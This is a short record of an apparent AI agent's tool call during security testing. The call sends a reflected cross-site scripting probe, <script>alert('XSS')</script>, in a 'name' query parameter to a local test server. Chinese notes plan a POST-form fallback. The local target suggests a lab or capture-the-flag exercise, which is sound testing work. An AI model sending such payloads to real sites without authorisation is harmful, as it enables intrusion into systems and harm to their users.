# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无反射则换POST表单","directly_call_identifier":"reflected_xss_name_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32848","concurrent":2,"keyword":"XSS","query-params":"name=\u003cscript\u003ealert('XSS')\u003c/script\u003e","timeout":10},"identifier":"reflected_xss_name_probe","next_movements":[{"content":"针对/page的name参数测试反射型XSS payload","id":"reflected_xss_name_test","op":"add"}],"server_name":""}
```

